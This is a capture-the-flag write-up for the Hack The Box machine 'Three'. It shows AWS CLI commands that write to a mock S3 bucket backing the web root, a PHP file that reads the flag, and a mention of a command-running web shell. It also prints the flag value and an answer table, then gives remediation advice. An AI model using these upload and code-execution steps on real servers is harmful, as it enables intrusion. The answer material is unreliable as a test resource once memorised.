# Hack The Box — Three

![platform](https://img.shields.io/badge/platform-HackTheBox-9FEF00)
![OS](https://img.shields.io/badge/OS-Linux-FCC624)
![difficulty](https://img.shields.io/badge/difficulty-Very%20Easy-2ECC71)

> **Target:** 10.129.143.58 &nbsp; **OS:** Linux (Ubuntu) &nbsp; **Difficulty:** Very Easy &nbsp; **Attack path:** vhost enumeration → `s3.thetoppers.htb` mock Amazon S3 → writable bucket backs the web root → upload PHP → code execution → flag

## Summary

Three runs a static band website (`thetoppers.htb`) on Apache. The site's contact e-mail reveals the internal domain, and enumeration of sub-domains uncovers **`s3.thetoppers.htb`**, which answers `{"status": "running"}` — a mock **Amazon S3** service. With throwaway credentials the AWS CLI lists a bucket named `thetoppers.htb` that stores the website's own files (`index.php`, `images/`, `.htaccess`). Because that bucket **is** the Apache document root, uploading a `.php` file and requesting it gives server-side code execution, which reads the flag from `/var/www/flag.txt`.

## 1. Reconnaissance

![recon](images/t1_recon.png)

| Port | Service | Version |
|------|---------|---------|
| 22/tcp | SSH | OpenSSH 7.6p1 (Ubuntu) |
| 80/tcp | HTTP | Apache 2.4.29 (Ubuntu) |

The homepage's **Contact** section lists `mail@thetoppers.htb` → domain **thetoppers.htb**. With no DNS server available, hostnames are mapped by adding them to **`/etc/hosts`**:

```
10.129.143.58   thetoppers.htb s3.thetoppers.htb
```

Sub-domain enumeration reveals **`s3.thetoppers.htb`**, which returns `{"status": "running"}` — an **Amazon S3** endpoint (a local mock/LocalStack-style service).

## 2. Interacting with S3

S3 is driven with the **AWS CLI** (`awscli`). It only needs `aws configure` with any dummy key/secret, then the custom endpoint. Listing buckets shows the web bucket:

![s3 + rce](images/t2_s3_rce.png)

```bash
export AWS_ACCESS_KEY_ID=test AWS_SECRET_ACCESS_KEY=test
aws --endpoint-url=http://s3.thetoppers.htb s3 ls
#  thetoppers.htb
aws --endpoint-url=http://s3.thetoppers.htb s3 ls s3://thetoppers.htb
#  PRE images/ , .htaccess , index.php
```

The bucket holds the live website files — so it **is** the Apache document root.

## 3. Upload to RCE → flag

Any `.php` file copied into the bucket is served by Apache and executed. A small PHP reader lists `/var/www` and prints the flag:

```php
<?php
print_r(scandir('/var/www'));
echo file_get_contents('/var/www/flag.txt');
?>
```

```bash
aws --endpoint-url=http://s3.thetoppers.htb s3 cp x.php s3://thetoppers.htb/
curl -s http://thetoppers.htb/x.php
#  flag.txt found in /var/www
#  a980d99281a28d638ac68b9bf9453c2b
```

> A full interactive web shell (PHP passing `$_GET` input to a command function) works the same way and yields a shell as `www-data`.

## Flag

| Flag | Value |
|------|-------|
| flag | `a980d99281a28d638ac68b9bf9453c2b` |

## Task answers

| # | Question | Answer |
|---|----------|--------|
| 1 | How many TCP ports are open? | 2 |
| 2 | Domain of the email in the Contact section? | thetoppers.htb |
| 3 | Linux file to resolve hostnames without DNS? | /etc/hosts |
| 4 | Sub-domain discovered during enumeration? | s3.thetoppers.htb |
| 5 | Service running on the sub-domain? | Amazon S3 |
| 6 | CLI utility to interact with the service? | awscli |
| 7 | Command to set up the AWS CLI installation? | aws configure |
| 8 | Command to list all S3 buckets? | aws s3 ls |
| 9 | Web scripting language the server runs? | PHP |

## Remediation

- **Restrict bucket permissions** — anonymous/authenticated write to a bucket that backs a web root is the whole bug. Deny `PutObject` to untrusted principals.
- **Never serve an S3 bucket directly as executable web root**; serve static assets only, with script execution disabled.
- **Disable PHP execution** for upload/asset directories (`php_admin_flag engine off`).
- **Require real IAM authentication** on the S3 endpoint instead of accepting dummy credentials.

---

*For authorized Hack The Box lab use / educational purposes only.*
